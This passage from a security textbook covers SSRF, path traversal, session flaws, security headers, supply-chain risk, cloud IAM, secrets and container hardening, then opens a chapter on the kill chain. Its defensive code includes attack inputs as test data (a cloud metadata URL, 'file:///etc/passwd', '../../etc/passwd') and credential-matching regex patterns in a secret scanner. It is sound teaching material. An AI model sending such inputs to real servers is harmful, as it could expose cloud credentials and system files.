Many applications fetch URLs on a user’s behalf: importing a profile picture from a link, generating link previews, calling webhooks. **Server-side request forgery (SSRF)** tricks the server into fetching a URL the attacker chooses, including internal addresses the attacker cannot reach directly. The most valuable target in the cloud is the **instance metadata service** at `169.254.169.254` (Section 3.2), which on many platforms hands out temporary credentials for the server’s cloud role. In the 2019 Capital One breach, an SSRF flaw in a misconfigured web application firewall was used to obtain such credentials and copy data on more than 100 million people from cloud storage.

Defences combine several layers:

- validate URLs against an **allowlist** of permitted destinations where possible;
- otherwise block requests to private, loopback, link-local and reserved addresses, after resolving the hostname;
- disable unneeded URL schemes such as `file://`;
- on the network side, stop application servers reaching internal services they do not need;
- in the cloud, require the session-token version of the metadata service (such as AWS IMDSv2), which simple SSRF requests cannot satisfy, and give servers least-privilege roles.

A basic URL check looks like this:

```python
"""Defending a 'fetch this URL for me' feature against server-side request forgery."""
import ipaddress, socket
from urllib.parse import urlparse

def is_safe_url(url: str) -> bool:
    parts = urlparse(url)
    if parts.scheme not in ("http", "https") or not parts.hostname:
        return False
    try:                                   # check EVERY address the name resolves to
        infos = socket.getaddrinfo(parts.hostname, parts.port or 443)
    except socket.gaierror:
        return False
    for *_, sockaddr in infos:
        ip = ipaddress.ip_address(sockaddr[0])
        if ip.is_private or ip.is_loopback or ip.is_link_local or ip.is_reserved:
            return False
    return True

for url in ["http://169.254.169.254/latest/meta-data/", "http://127.0.0.1:8080/admin",
            "http://localhost/", "file:///etc/passwd", "http://10.0.0.5/"]:
    print(f"{url:45} {'allowed' if is_safe_url(url) else 'BLOCKED'}")
```

Output:

```text
http://169.254.169.254/latest/meta-data/      BLOCKED
http://127.0.0.1:8080/admin                   BLOCKED
http://localhost/                             BLOCKED
file:///etc/passwd                            BLOCKED
http://10.0.0.5/                              BLOCKED
```

This check is necessary but not sufficient, which is why the other layers matter. An attacker can use **DNS rebinding**, a domain that resolves to a public address when checked and a private one a moment later when fetched, or a public URL that redirects to an internal one. Robust implementations connect to the exact address they validated, refuse redirects or re-validate each one, and run the fetcher in a network zone that has no route to internal services.

### 7.8 Path traversal and file uploads

When an application builds a file path from user input, sequences like `../` can climb out of the intended folder and read or overwrite other files, an attack called **path traversal**. The fix is to resolve the full path and confirm it is still inside the allowed directory:

```python
"""Path traversal: keep user-supplied file names inside the intended folder."""
import os

BASE = os.path.realpath("uploads")

def safe_path(filename: str) -> str:
    path = os.path.realpath(os.path.join(BASE, filename))
    if os.path.commonpath([BASE, path]) != BASE:
        raise PermissionError(f"blocked: {filename}")
    return path

os.makedirs("uploads", exist_ok=True)
for name in ["menu.pdf", "../../etc/passwd", "/etc/shadow", "photos/../menu.pdf"]:
    try:
        print(f"{name:20} -> {os.path.relpath(safe_path(name))}")
    except PermissionError as e:
        print(f"{name:20} -> {e}")
```

Output:

```text
menu.pdf             -> uploads/menu.pdf
../../etc/passwd     -> blocked: ../../etc/passwd
/etc/shadow          -> blocked: /etc/shadow
photos/../menu.pdf   -> uploads/menu.pdf
```

Note the third case: `os.path.join` discards the base entirely when given an absolute path, a surprise that has caused real vulnerabilities. Resolving with `realpath` also follows symbolic links, which could otherwise point outside the folder.

File uploads add more risks. An uploaded file with a server-side script extension might be executed by the web server; an image might contain a malicious payload for a vulnerable image library; a huge file might exhaust storage. Defences: generate your own file names rather than trusting the user’s, check type by content rather than extension, limit sizes, store uploads outside the web root or in separate object storage, serve them from a different domain, and scan them for malware.

### 7.9 Authentication and session failures

Chapter 5 covered authentication in depth. In web applications, the recurring failures are:

- **Credential stuffing**: attackers try username and password pairs leaked from other sites, at huge scale, relying on reuse. Defences are MFA, checking passwords against breach lists, rate limiting, bot detection and monitoring for many failed logins across many accounts from one source.
- **Weak session management**: session IDs that are predictable, exposed in URLs, not renewed after login (allowing **session fixation**, where the attacker plants a known session ID before the victim logs in) or never expired. Use the framework’s session handling, generate IDs with a CSPRNG, issue a new ID at login, expire sessions, and set cookie attributes correctly.
- **User enumeration**: login, registration or reset pages that reveal whether an account exists (Section 2.9).
- **Missing rate limits** on login, reset and one-time-code endpoints, allowing unlimited guessing. A six-digit code has only a million possibilities.

Cookie attributes are a compact checklist: `Secure` (send only over HTTPS), `HttpOnly` (not readable by JavaScript), `SameSite=Lax` or `Strict` (not sent cross-site), a narrow `Path` and `Domain`, and a sensible expiry.

### 7.10 Misconfiguration and security headers

Security misconfiguration ranks second in the 2025 Top 10 because so much can be misconfigured: default admin passwords, directory listings left on, debug modes that show stack traces and secrets in error pages, sample applications left installed, unnecessary HTTP methods enabled, permissive cross-origin settings, and cloud storage left public (Chapter 8). The defences are the hardening steps of Section 6.5 applied to web servers and frameworks: minimal installs, secure defaults, generic error messages for users with details only in server logs, and automated configuration checks.

Browsers also support **security headers** that turn on extra protections. This test server sends the important ones:

```python
"""A test web server that sends common security headers."""
from http.server import HTTPServer, SimpleHTTPRequestHandler

SECURITY_HEADERS = {
    "Content-Security-Policy": "default-src 'self'; script-src 'self'; frame-ancestors 'none'",
    "Strict-Transport-Security": "max-age=31536000; includeSubDomains",
    "X-Content-Type-Options": "nosniff",
    "Referrer-Policy": "strict-origin-when-cross-origin",
    "Permissions-Policy": "camera=(), microphone=(), geolocation=()",
}

class Handler(SimpleHTTPRequestHandler):
    server_version = "demo"          # don't advertise software versions
    sys_version = ""
    def end_headers(self):
        for name, value in SECURITY_HEADERS.items():
            self.send_header(name, value)
        self.send_header("Set-Cookie", "session=abc123; Secure; HttpOnly; SameSite=Lax; Path=/")
        super().end_headers()

HTTPServer(("127.0.0.1", 8000), Handler).serve_forever()
```

With it running, ask for just the headers (the date, length and modification-time headers are omitted here):

```console
$ curl -sI http://127.0.0.1:8000/
HTTP/1.0 200 OK
Server: demo 
Content-type: text/html; charset=utf-8
Content-Security-Policy: default-src 'self'; script-src 'self'; frame-ancestors 'none'
Strict-Transport-Security: max-age=31536000; includeSubDomains
X-Content-Type-Options: nosniff
Referrer-Policy: strict-origin-when-cross-origin
Permissions-Policy: camera=(), microphone=(), geolocation=()
Set-Cookie: session=abc123; Secure; HttpOnly; SameSite=Lax; Path=/
```

| Header | What it does |
| --- | --- |
| Content-Security-Policy | Limits where scripts, styles, images and frames may load from; `frame-ancestors 'none'` also stops other sites framing the page, which defeats **clickjacking** (tricking users into clicking hidden buttons) |
| Strict-Transport-Security | Tells browsers to use only HTTPS for this site for a year (Section 4.9). Browsers ignore it over plain HTTP, so it only takes effect on a real HTTPS site |
| X-Content-Type-Options: nosniff | Stops browsers guessing a file’s type, which could turn an uploaded text file into a script |
| Referrer-Policy | Limits how much of the page URL is sent to other sites in the `Referer` header, protecting tokens in URLs |
| Permissions-Policy | Turns off powerful browser features the site does not use |

Headers are cheap and valuable, but they are a second layer. A CSP does not excuse unescaped output, and HSTS does not fix a weak TLS configuration.

### 7.11 Software supply chain

Modern applications are mostly other people’s code. A typical web project pulls in hundreds or thousands of open-source packages, directly and through their own dependencies, plus container base images, build tools and third-party scripts loaded into the browser. The 2025 Top 10 gave this its own category, third on the list. The risks include:

- **Known vulnerabilities** in dependencies, as with Log4Shell (Section 1.2).
- **Malicious packages**: **typosquatting** (publishing `reqeusts` to catch people who mistype `requests`), **dependency confusion** (publishing a public package with the same name as a company’s internal one, so build tools fetch the attacker’s version), and hijacked maintainer accounts pushing poisoned updates.
- **Compromised build systems**, as with SolarWinds, and compromised maintainers, as with the XZ backdoor.
- **Third-party scripts** in the browser, such as analytics or chat widgets, which run with full access to every page that includes them.

Defences:

| Practice | What it does |
| --- | --- |
| Software composition analysis (SCA) | Scans dependencies against vulnerability databases; tools include GitHub Dependabot, OWASP Dependency-Check, `pip-audit` and `npm audit` |
| Lock files and pinned versions | Make builds reproducible and stop silent upgrades to a compromised release |
| Software bill of materials (SBOM) | A machine-readable inventory of every component in a product, in formats such as SPDX and CycloneDX, so you can answer “are we affected?” in minutes |
| Signed artifacts and provenance | Sign builds and record how they were made (for example with Sigstore and the SLSA framework) so consumers can verify them |
| Private registries and scoped names | Defeat dependency confusion |
| Subresource Integrity | A hash in the `<script>` tag so the browser refuses a third-party script that has changed |
| Fewer dependencies | Every package you do not add cannot hurt you |

### 7.12 APIs

Mobile apps, single-page web apps and partner integrations all talk to back-end **APIs**, usually JSON over HTTP. APIs suffer every vulnerability above, plus some of their own, and they are often less carefully protected than the visible website because nobody sees them. OWASP’s API Security Top 10 (2023 edition) is led by **broken object-level authorisation**, the API name for IDOR, followed by broken authentication and broken object-property-level authorisation, which covers APIs that return more fields than the client needs (exposing internal data) or accept more fields than they should (letting a client set `"is_admin": true`, called **mass assignment**). Other entries include unrestricted resource consumption (no rate limits or size limits) and poor inventory of old API versions still running. Defences: authorisation checks per object and per field, explicit allowlists of accepted and returned fields, rate limits, an API gateway with central authentication, and an inventory of every API and version in production.

### 7.13 Building security in: the secure development lifecycle

Finding vulnerabilities after release is expensive; preventing them is cheap. A **secure software development lifecycle (SSDLC)** builds security activities into every stage, an approach often called **shifting left**:

| Stage | Security activity |
| --- | --- |
| Requirements | Identify security and privacy requirements; classify the data involved |
| Design | Threat model new features (Section 2.8); use proven frameworks and patterns |
| Implementation | Secure coding standards; peer code review; secrets kept out of code |
| Build | **Static application security testing (SAST)** scans source code for vulnerable patterns; SCA scans dependencies; secret scanning |
| Test | **Dynamic application security testing (DAST)** probes the running application; security unit tests for access control |
| Release | Penetration testing for significant changes; signed builds |
| Operate | Monitoring and logging; vulnerability disclosure programme or bug bounty; fast patching |

Frameworks such as the NIST Secure Software Development Framework (SP 800-218) and OWASP SAMM help organisations measure and improve these practices. Penetration testing, in which authorised testers attack the application as a real adversary would, is the subject of the ethical hacking books in this library.

### 7.14 Worked example: reviewing a feature before release

A developer submits a new “order history” feature for a bakery’s web shop. The endpoint is `GET /api/orders?user_id=57&sort=date`, which returns a customer’s orders as JSON, and a page that shows them with each order’s delivery note. A security review, using this chapter as a checklist, produces these findings:

| Finding | Category | Risk | Fix |
| --- | --- | --- | --- |
| The endpoint returns orders for whatever `user_id` is passed; changing 57 to 58 shows another customer’s orders | Broken access control (IDOR) | High: every customer’s addresses and orders exposed | Ignore `user_id` from the client; use the ID from the authenticated session |
| `sort` is pasted into the SQL `ORDER BY` clause | SQL injection | High | Map allowed values (`date`, `total`) to fixed column names; reject anything else |
| Delivery notes, typed by customers, are inserted into the page with `innerHTML` | Stored XSS | High: a note could run script in the staff dashboard too | Use `textContent`; add a strict CSP |
| The JSON includes each order’s internal fraud score and full card BIN | Excessive data exposure | Medium | Return only the fields the page needs |
| No rate limit on the endpoint | Resource consumption, enumeration | Medium | Rate-limit per session |
| Errors return a stack trace including the database host name | Security misconfiguration | Low to medium | Generic error responses; log details server-side |
| No audit log of which staff viewed which orders | Logging failure | Low | Log access to personal data |

Three high-risk issues in one small feature is not unusual; it is why review matters. Each fix is a few lines, and automated tests for each (a request as the wrong user, a malicious sort value, a note containing a script tag) stop them coming back.

### Exercises

1. Explain why “never trust the client” means a price shown in a hidden form field must not be used by the server when charging a card.
2. Run `idor.py`, then change the fixed function so administrators may view any invoice while customers may view only their own. Test both cases.
3. In `sqli.py`, change the attack string so that the unsafe function returns only the `rosa` row. Then explain why the safe version is immune to any such change.
4. Why can a parameterised query not protect a column name in `ORDER BY`, and how should a program handle user-chosen sort orders?
5. Classify each as stored, reflected or DOM-based XSS: (a) a forum signature containing a script; (b) a search page that prints “no results for” followed by the search term; (c) JavaScript that reads `location.hash` and writes it into the page with `innerHTML`.
6. Explain how SameSite cookies prevent CSRF, and why changing state with GET requests is still a bad idea.
7. Explain DNS rebinding and describe how you would change `is_safe_url` and the fetching code so that a rebinding attack fails.
8. Write a function for `traversal.py` that also rejects file names containing anything other than letters, digits, hyphens, underscores and a single dot, and explain why an allowlist is stronger than a blocklist.
9. Start `headers_server.py` and use `curl -sI` to confirm its headers. Then write a CSP that also allows images from `https://images.bakery.example` and scripts from nowhere except the site itself.
10. A company discovers a critical vulnerability in a popular open-source library. Explain how an SBOM and SCA tooling help it respond, and what it would have to do without them.

### Key takeaways

- Never trust the client; every important check happens on the server.
- Broken access control is the top web risk: check authorisation for every object on every request, deny by default.
- Injection comes from mixing code and data. Parameterised queries, argument lists and auto-escaping templates keep them apart.
- Escape output for its context and use CSP and HttpOnly cookies against XSS; SameSite cookies and tokens stop CSRF.
- SSRF turns the server against its own network; block internal destinations and protect cloud metadata.
- Security headers, careful configuration and supply-chain hygiene (SCA, lock files, SBOMs, signed builds) close common gaps.
- Build security into every stage of development; a short review before release finds most serious flaws.

## Chapter 8: Cloud and container security basics

Most new systems are built in the cloud, on platforms such as Amazon Web Services (AWS), Microsoft Azure and Google Cloud, and packaged in containers. The cloud does not make security someone else’s problem. It changes which problems are yours, makes some old ones disappear, and introduces new ones, above all misconfiguration and identity mistakes that can expose data to the whole internet in a single click. This chapter covers the essentials.

### 8.1 Service models and the shared responsibility model

Cloud services come in three main models:

- **Infrastructure as a service (IaaS)**: virtual machines, networks and storage. You manage everything from the operating system up. Examples: AWS EC2, Azure Virtual Machines, Google Compute Engine.
- **Platform as a service (PaaS)**: the provider runs the operating system and runtime; you deploy code or use managed services such as databases. Examples: managed databases, serverless functions, app hosting platforms.
- **Software as a service (SaaS)**: complete applications delivered over the web. Examples: Microsoft 365, Google Workspace, Salesforce, Slack.

Every provider publishes a **shared responsibility model** that divides security duties between provider and customer. The short version: the provider is responsible for security *of* the cloud; you are responsible for security *in* the cloud.

| Responsibility | IaaS | PaaS | SaaS |
| --- | --- | --- | --- |
| Physical data centres, hardware, hypervisor | Provider | Provider | Provider |
| Operating system patching | **Customer** | Provider | Provider |
| Runtime, middleware | **Customer** | Provider | Provider |
| Application code | **Customer** | **Customer** | Provider |
| Network rules and firewall configuration | **Customer** | Shared | Provider |
| Identity and access: who may do what | **Customer** | **Customer** | **Customer** |
| Data classification, protection and backups | **Customer** | **Customer** | **Customer** |
| Configuration of the service’s security settings | **Customer** | **Customer** | **Customer** |

The bottom three rows never move to the provider. Whatever model you use, you decide who has access, what data goes in, and how the service is configured, and most cloud breaches happen in exactly those rows. Provider infrastructure failures that expose customer data are rare; customer misconfigurations are routine.

### 8.2 Identity is the control plane

In a traditional data centre, an attacker who wanted to delete your servers had to get into the building or the network. In the cloud, everything, from creating servers to deleting backups, is an API call authorised by an identity. Whoever holds a powerful cloud credential effectively owns the environment, from anywhere in the world. Cloud IAM is therefore the most important cloud security control.

The key concepts are similar across providers:

- **Users** for people, ideally federated from the company’s identity provider through SSO rather than created as separate cloud accounts.
- **Roles** (AWS IAM roles, Azure managed identities, Google service accounts) for workloads. A virtual machine, function or build pipeline assumes a role and receives **temporary credentials** that expire automatically, so no long-lived secret needs to be stored.
- **Policies**: documents that grant permissions. An AWS policy lists statements, each with an effect (Allow or Deny), actions (such as `s3:GetObject`), resources and optional conditions.
- **The root or owner account**: the account created when the cloud account was opened, with unlimited power. Lock it with phishing-resistant MFA, remove any access keys, and never use it for daily work.

Over-broad policies are the most common cloud IAM mistake. A developer in a hurry grants `"Action": "*"` and `"Resource": "*"` to make an error go away, and a single leaked key can then do anything. Policy review can be automated. This small linter flags the most dangerous patterns in AWS-style policy documents:

```python
"""Flag risky statements in an AWS-style IAM policy document."""
import json, sys

def findings(policy):
    for i, st in enumerate(policy.get("Statement", [])):
        if st.get("Effect") != "Allow":
            continue
        actions = st.get("Action", [])
        actions = [actions] if isinstance(actions, str) else actions
        resources = st.get("Resource", [])
        resources = [resources] if isinstance(resources, str) else resources
        principal = st.get("Principal")
        if any(a == "*" or a.endswith(":*") for a in actions):
            yield i, "wildcard action: " + ", ".join(a for a in actions if a.endswith("*"))
        if "*" in resources:
            yield i, "applies to every resource ('*')"
        if principal in ("*", {"AWS": "*"}) and "Condition" not in st:
            yield i, "public principal with no condition: anyone on the internet"

policy = json.load(open(sys.argv[1]))
problems = list(findings(policy))
for idx, msg in problems:
    print(f"statement {idx}: {msg}")
print(f"{len(problems)} finding(s)")
```

A risky policy, `bad_policy.json`, grants full storage access everywhere and makes a bucket of customer exports world-readable:

```text
{
  "Version": "2012-10-17",
  "Statement": [
    {"Effect": "Allow", "Action": "s3:*", "Resource": "*"},
    {"Effect": "Allow", "Principal": "*", "Action": "s3:GetObject",
     "Resource": "arn:aws:s3:::bakery-customer-exports/*"}
  ]
}
```

A least-privilege policy, `good_policy.json`, lets an upload service read and write only one folder of one bucket:

```text
{
  "Version": "2012-10-17",
  "Statement": [
    {"Effect": "Allow",
     "Action": ["s3:GetObject", "s3:PutObject"],
     "Resource": "arn:aws:s3:::bakery-order-uploads/incoming/*"}
  ]
}
```

```console
$ python3 policy_lint.py bad_policy.json
statement 0: wildcard action: s3:*
statement 0: applies to every resource ('*')
statement 1: public principal with no condition: anyone on the internet
3 finding(s)
$ python3 policy_lint.py good_policy.json
0 finding(s)
```

Real tools go much further: AWS IAM Access Analyzer, for example, reasons mathematically about policies to report which resources are reachable from outside your account, and every provider can suggest tighter policies based on which permissions an identity has actually used.

### 8.3 Misconfiguration: the leading cloud risk

The cloud makes it easy to create resources, and equally easy to create them insecurely. The most common and damaging misconfigurations are:

| Misconfiguration | Consequence | Prevention |
| --- | --- | --- |
| Storage bucket or blob container readable by the public | Data exposed to anyone who finds the URL; automated scanners look constantly | Account-level “block public access” settings; deny-by-default policies; alerts on any public resource |
| Security group or firewall rule allowing `0.0.0.0/0` to SSH, RDP or a database | Brute-force attacks and exploitation within minutes | Restrict management ports to known addresses or remove them in favour of managed access services |
| Databases or search clusters exposed with no authentication | Data theft, ransom notes left in the database | Private networking only; authentication always on |
| Logging disabled | No record of what an attacker did | Turn on audit logging for every account and region, stored in a separate, locked-down account |
| Long-lived access keys for people or workloads | Keys leak through code, laptops and logs | SSO for people; roles and temporary credentials for workloads |
| Snapshots and backups shared publicly or with the wrong account | Full copies of disks exposed | Review sharing; encrypt with customer-managed keys |

Because cloud environments change constantly, organisations monitor configuration continuously with **cloud security posture management (CSPM)** tools, which compare every resource against benchmarks such as the CIS Benchmarks for each provider and alert on drift. Providers offer built-in versions, such as AWS Security Hub, Microsoft Defender for Cloud and Google Security Command Center. Broader **cloud-native application protection platforms (CNAPP)** combine posture management with workload, container and identity protection.

The strongest preventive control is to make the secure configuration the only possible one. Organisation-wide guardrails, such as AWS service control policies and Azure Policy, can forbid public buckets, unencrypted storage or disabling logs in every account, whatever an individual administrator tries.

### 8.4 Secrets management

Applications need secrets: database passwords, API keys, signing keys. The classic mistake is putting them in source code, configuration files or container images, where they are copied to every developer laptop, build server and code repository. Attackers run bots that scan public code repositories for credentials, and leaked cloud keys are typically abused within minutes.

The fix has three parts:

1. **Do not have the secret at all** where possible: use roles and temporary credentials, and workload identity federation for build pipelines (Section 5.10).
2. **Store the rest in a secrets manager**, such as AWS Secrets Manager, Azure Key Vault, Google Secret Manager or HashiCorp Vault, which encrypts them, controls and logs access, and can rotate them automatically. Applications fetch secrets at runtime or receive them as environment variables.
3. **Scan for leaks** before they happen, with pre-commit hooks and repository scanning, and rotate any secret that is ever exposed.

Scanning works by looking for patterns that secrets follow. This simple scanner checks a folder:

```python
"""Scan files for things that look like leaked secrets."""
import re, sys, pathlib

PATTERNS = {
    "AWS access key ID": re.compile(r"\b(AKIA|ASIA)[0-9A-Z]{16}\b"),
    "Private key block": re.compile(r"-----BEGIN (?:RSA |EC |OPENSSH )?PRIVATE KEY-----"),
    "GitHub token": re.compile(r"\bgh[pousr]_[A-Za-z0-9]{36,}\b"),
    "Generic assignment": re.compile(r"(?i)(password|secret|api_key|token)\w*\s*=\s*['\"][^'\"]{8,}['\"]"),
}

hits = 0
for path in pathlib.Path(sys.argv[1]).rglob("*"):
    if not path.is_file():
        continue
    for lineno, line in enumerate(path.read_text(errors="ignore").splitlines(), 1):
        for name, pattern in PATTERNS.items():
            if pattern.search(line):
                hits += 1
                print(f"{path}:{lineno}: {name}")
print(f"{hits} possible secret(s) found")
```

Test it on a small project with one bad file, `repo/deploy.py`, which uses the example key that appears in AWS’s own documentation:

```text
import boto3
# TODO move to env vars
AWS_KEY = "AKIAIOSFODNN7EXAMPLE"
db_password = "Bakery-Prod-2026!"
```

and one good file, `repo/config/settings.py`:

```text
import os
DB_PASSWORD = os.environ["DB_PASSWORD"]   # read at runtime, never committed
```

```console
$ python3 secret_scan.py repo
repo/deploy.py:3: AWS access key ID
repo/deploy.py:4: Generic assignment
2 possible secret(s) found
```

The good file passes because it holds no secret, only an instruction to read one at runtime. Production scanners such as Gitleaks, TruffleHog and the secret scanning built into code hosting platforms know hundreds of credential formats and can check with the issuing service whether a found key is live. Remember that deleting a secret in a later commit does not remove it from the repository’s history; once committed, rotate it.

### 8.5 Cloud networking and logging

Cloud networks follow the principles of Chapter 3 with different names. A **virtual private cloud (VPC)** or virtual network is your isolated network inside the provider. Subnets can be public (with a route to the internet) or private. **Security groups** act as stateful firewalls attached to individual resources, and network access control lists filter traffic at subnet level. Good practice keeps databases and internal services in private subnets with no inbound internet route, exposes only load balancers publicly, uses private endpoints to reach provider services without crossing the internet, and replaces SSH and RDP exposure with managed access services such as AWS Systems Manager Session Manager or Azure Bastion.

Every provider records API activity: **AWS CloudTrail**, **Azure Activity Log** and **Google Cloud Audit Logs**. These logs show who created, changed or deleted what, from where, and they are the foundation of cloud detection and investigation. Turn them on everywhere, send them to a separate security account the production administrators cannot modify, and alert on high-risk events such as root account use, logging being disabled, new access keys, and policies being made public.

### 8.6 Containers

A **container** packages an application with its libraries into an image that runs the same way anywhere, isolated from other containers by kernel features (namespaces and control groups) rather than by a separate operating system as with virtual machines. Containers share the host’s kernel, which makes them light and fast, and also means the isolation is weaker than a virtual machine’s: a kernel vulnerability or a dangerous configuration can let code escape to the host.

Container security has two halves: what goes into the image, and how it runs.

**Build secure images:**

- Start from a small, maintained, pinned base image, so there is less software to be vulnerable.
- Scan images for known vulnerabilities in the build pipeline (tools include Trivy and Grype) and rebuild regularly to pick up patches.
- Never put secrets in images; anyone who can pull the image can extract them from its layers.
- Run as a non-root user.
- Sign images and allow only signed images from trusted registries to run.

Here is a minimal Dockerfile that follows these rules:

```text
# Pin the base image to a specific, minimal version
FROM python:3.13-alpine3.20

# Create an unprivileged user instead of running as root
RUN adduser -D -u 10001 appuser
WORKDIR /app
COPY --chown=root:root app.py .

USER appuser
CMD ["python", "app.py"]
```

The application, `app.py`, reports who it runs as and tries to tamper with a system file:

```python
import os
print("running as uid", os.getuid())
try:
    open("/etc/hacked", "w").write("x")
    print("wrote to /etc: filesystem is writable")
except OSError as e:
    print("cannot write to /etc:", e.strerror)
```

**Run containers with least privilege.** Compare three ways of running the same image:

```console
$ docker build -q -t bakery-app:1.0 .
$ docker run --rm bakery-app:1.0
running as uid 10001
cannot write to /etc: Permission denied
$ docker run --rm --user 0 bakery-app:1.0
running as uid 0
wrote to /etc: filesystem is writable
$ docker run --rm --read-only --cap-drop ALL --security-opt no-new-privileges bakery-app:1.0
running as uid 10001
cannot write to /etc: Read-only file system
```

The default run uses the image’s unprivileged user. Overriding it with `--user 0` shows what happens with the root default most images still use: a compromised application could modify the container’s files. The hardened run adds a read-only root filesystem, drops all Linux capabilities and blocks privilege escalation through setuid programs (Section 6.2). Never run containers with `--privileged` or mount the Docker socket into them, because either gives the container control of the host.

### 8.7 Kubernetes and serverless in brief

**Kubernetes** orchestrates containers across clusters of machines, and it has a large attack surface of its own. Its API server is the control plane, so it must not be exposed to the internet without strong authentication. Its **role-based access control** must follow least privilege, especially for service accounts used by workloads. **Network policies** should restrict which pods may talk to which, since by default every pod can reach every other. **Pod security standards** should forbid privileged containers and running as root. Secrets stored in Kubernetes are only base64-encoded by default (Section 4.11) unless encryption at rest is enabled. Managed Kubernetes services handle some of this, but configuration is still the customer’s job.

**Serverless** functions (AWS Lambda, Azure Functions, Google Cloud Functions) remove server management entirely: you supply code, and the provider runs it on demand. The provider patches the operating system, and functions are short-lived, which removes some attacks. What remains is the application’s own security (injection works just as well against a function) and above all its permissions: give each function its own narrowly scoped role, because a function with an administrator role is an administrator key waiting to be abused through any bug in its code.

### 8.8 SaaS security

Organisations use dozens or hundreds of SaaS applications, each holding company data. The customer’s share of responsibility is identity, configuration and data, and attackers exploit all three. In 2024, for example, attackers used credentials stolen by information-stealing malware to log in to customer accounts on a major cloud data platform and extract data from many organisations; the accounts lacked MFA, and some credentials were years old. The platform itself was not breached; its customers’ logins were.

The essentials for SaaS:

- put every SaaS application behind SSO with phishing-resistant MFA, and disable local logins that bypass it;
- review sharing settings, especially public links and external sharing;
- control which third-party applications users can connect with OAuth (Section 5.6), since a malicious app with mailbox access needs no password;
- keep an inventory of SaaS in use, including shadow IT discovered through network or expense data;
- export audit logs to your own monitoring.

**SaaS security posture management (SSPM)** tools automate configuration checks across many SaaS applications.

### 8.9 Infrastructure as code

Modern cloud environments are increasingly defined in code, using tools such as Terraform, OpenTofu, AWS CloudFormation and Pulumi. **Infrastructure as code (IaC)** is a large security win: configurations are reviewed like code, versioned, repeatable and testable. Scanners such as Checkov and Trivy can check IaC templates for misconfigurations, such as a public bucket or an open security group, before anything is deployed, shifting cloud security left in exactly the way Section 7.13 described for application code. IaC also helps recovery: an environment destroyed by an attacker can be rebuilt from its definitions, as long as those definitions and the state files that track them are themselves protected, since they often contain sensitive details.

### 8.10 Worked example: securing a new cloud account

The bakery is moving its order system to a new AWS account. Before any application is deployed, a short baseline is applied. The same steps translate directly to Azure and Google Cloud.

| Step | Action | Principle |
| --- | --- | --- |
| 1 | Secure the root user: phishing-resistant MFA, no access keys, contact details current; then stop using it | Protect the most powerful identity |
| 2 | Connect the company identity provider; staff log in through SSO with MFA and receive roles, not long-lived keys | Identity as the control plane |
| 3 | Create separate accounts for production, development and security logging, governed by an organisation with guardrail policies | Segmentation and least common mechanism |
| 4 | Enable account-wide blocking of public storage access and default encryption | Secure by default |
| 5 | Turn on CloudTrail in all regions, delivered to the locked logging account; enable the threat detection service | Accounting; detection |
| 6 | Enable the posture management service against the CIS AWS Foundations Benchmark and fix findings | Continuous configuration checking |
| 7 | Design the network: databases in private subnets, only a load balancer public, no SSH from the internet | Minimal attack surface |
| 8 | Give the application its own role with permissions for only its bucket and database, checked with the policy linter and Access Analyzer | Least privilege |
| 9 | Store the database password in Secrets Manager with rotation; add secret scanning to the code repository | No secrets in code |
| 10 | Define everything in Terraform, scanned with Checkov in the pipeline | Infrastructure as code; shift left |
| 11 | Back up the database to a separate account with deletion protection, and test a restore | Recovery from compromise |
| 12 | Set billing alerts | Unexpected spend often signals stolen credentials used for cryptocurrency mining |

That last step surprises many people, but a sudden jump in compute spending is one of the most common signs of a compromised cloud account.

### Exercises

1. For each of these incidents, say whether the provider or the customer was responsible under the shared responsibility model: (a) an unpatched operating system on a virtual machine; (b) a public storage bucket; (c) a failed power supply in the provider’s data centre; (d) a SaaS user who shared a confidential folder publicly.
2. Explain why temporary credentials from roles are safer than long-lived access keys, and name a situation where each is used.
3. Write a least-privilege policy for a function that only needs to read objects under `reports/` in a bucket called `bakery-analytics`. Check it with `policy_lint.py`.
4. Extend `policy_lint.py` to flag statements that allow `iam:PassRole` or `iam:*`, and explain why permissions to manage permissions are especially dangerous.
5. Add a pattern to `secret_scan.py` for Slack tokens (which start with `xoxb-` or `xoxp-`), and create a test file to prove it works. Why does a pattern-based scanner produce false positives?
6. A developer accidentally commits an access key to a public repository and deletes it in the next commit five minutes later. List what must happen next, in order.
7. Run the container from Section 8.6 and try to install a package with `apk add curl` in the default and hardened modes. Explain the results.
8. Describe three ways Kubernetes defaults differ from a least-privilege configuration, and the setting that fixes each.

### Key takeaways

- The provider secures the cloud; you secure what you put in it. Identity, configuration and data are always the customer’s job.
- Cloud identity is the control plane: federate people through SSO, give workloads roles with temporary credentials, and keep policies least-privilege.
- Misconfiguration is the leading cloud risk; prevent it with guardrails and secure defaults, and detect it with continuous posture management.
- Keep secrets out of code and images; use secrets managers, scan for leaks and rotate anything exposed.
- Turn on cloud audit logs everywhere and protect them in a separate account.
- Build minimal, scanned, signed container images that run as non-root with read-only filesystems and no extra capabilities.
- Infrastructure as code makes cloud configuration reviewable, testable and recoverable.

## Chapter 9: How attacks unfold: the kill chain and ATT&CK

Real intrusions are not single events. They are campaigns of many steps, spread over hours, days or months, and each step leaves traces and offers defenders a chance to intervene. This chapter introduces the two models security teams use to describe that sequence, the Cyber Kill Chain and MITRE ATT&CK, and walks through a realistic ransomware intrusion step by step to show where it could have been stopped.

### 9.1 Attacks are chains

In Chapter 1 we noted that defenders have an advantage: an attacker must succeed at every step, while a defender needs to break only one. That idea only becomes useful when you can name the steps. Doing so lets a team ask precise questions. Which steps can we prevent? Which can we detect, and how quickly? Where would an attacker who got past our email filter be stopped next? If our antivirus failed, what would notice? Models of the attack sequence turn the vague goal of “being secure” into a map of specific opportunities.

### 9.2 The Cyber Kill Chain

In 2011, researchers at Lockheed Martin borrowed the military idea of a “kill chain”, the sequence of steps needed to strike a target, and applied it to intrusions. Their **Cyber Kill Chain** has seven stages:

| Stage | What the attacker does | Example defender actions |
| --- | --- | --- |
| 1. Reconnaissance | Researches the target: staff, email formats, technologies, exposed systems | Limit public information; monitor your own internet exposure |
| 2. Weaponisation | Builds the attack: a malicious document, an exploit, a phishing site | Mostly invisible to the defender; threat intelligence on attacker tooling |
| 3. Delivery | Sends it: email, malicious website, USB drive, exploit against an exposed service | Email filtering, web filtering, patching exposed services |
| 4. Exploitation | Triggers code execution through a vulnerability or a user’s action | Patching, exploit mitigations, user awareness, application control |
| 5. Installation | Installs malware or a backdoor for persistence | EDR, application allowlisting, least privilege |
| 6. Command and control | Establishes a channel to control the compromised system | Egress filtering, DNS and proxy monitoring |
| 7. Actions on objectives | Steals data, encrypts systems, sabotages, moves on to other targets | Segmentation, data loss prevention, backups, detection and response |

